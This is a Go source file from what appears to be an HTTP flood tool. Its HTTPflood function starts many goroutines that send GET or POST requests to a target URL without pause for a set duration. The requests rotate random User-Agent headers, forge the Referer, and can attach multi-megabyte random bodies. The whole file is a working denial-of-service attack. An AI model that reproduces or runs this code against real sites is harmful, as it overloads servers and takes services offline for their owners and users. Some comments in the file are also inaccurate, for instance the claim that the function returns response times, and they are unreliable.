package httpFlood

import (
	"bytes"
	"crypto/rand"
	"fmt"
	"net/http"
	"sync"
	"time"

	"github.com/corpix/uarand"
)

var wg sync.WaitGroup

// HTTPFlood is a function that sends a request to the specified URL
// and returns the response time in milliseconds
func HTTPflood(website string, reqMethod string, size int, threads int, duration int) {

	// Generate a random request body with the specified size
	body := generateRandomBody(size)

	ticker := time.NewTicker(time.Duration(duration) * time.Second)

	// create a goroutine for each request

	// loop 4 times
	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			// loop workload times
			for {
				select {
				case <-ticker.C:
					return
				default:

					requestFlood(reqMethod, website, body)
				}
			}
		}()
	}
	wg.Wait()
}

func requestFlood(reqMethod string, website string, body *bytes.Buffer) {
	// Make the HTTP request
	var err error
	client := &http.Client{}
	if reqMethod == "GET" {
		req, err := http.NewRequest("GET", website, nil)
		if err != nil {
			fmt.Println(err)
			return
		}
		req.Header.Set("User-Agent", uarand.GetRandom())
		req.Header.Set("Referer", website)

		resp, err := client.Do(req)
		if err != nil {
			fmt.Println(err)
			return
		}
		defer resp.Body.Close()

	} else if reqMethod == "POST" {
		req, err := http.NewRequest("POST", website, body)
		if err != nil {
			fmt.Println(err)
			return
		}
		//resp, err = http.Post(website, "application/x-www-form-urlencoded", body)
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		req.Header.Set("User-Agent", uarand.GetRandom())
		req.Header.Set("Referer", website)

		resp, err := client.Do(req)
		if err != nil {
			fmt.Println(err)
			return
		}

		defer resp.Body.Close()

	} else {
		fmt.Println("Error: Invalid request method")
		return
	}
	if err != nil {
		fmt.Println(err)
		return
	}
}

// Generates a random request body with the specified size in MB
func generateRandomBody(size int) *bytes.Buffer {
	// Calculate the number of bytes needed for the body
	numBytes := size * 1024 * 1024

	// Generate a random string of the required length
	bodyStr := generateRandomString(numBytes)

	resp := bytes.NewBuffer([]byte(bodyStr))

	return resp
}

// Generates a random string with the specified number of bytes
func generateRandomString(numBytes int) string {
	randBytes := make([]byte, numBytes)
	_, err := rand.Read(randBytes)
	if err != nil {
		fmt.Println(err)
		return ""
	}
	return string(randBytes)
}
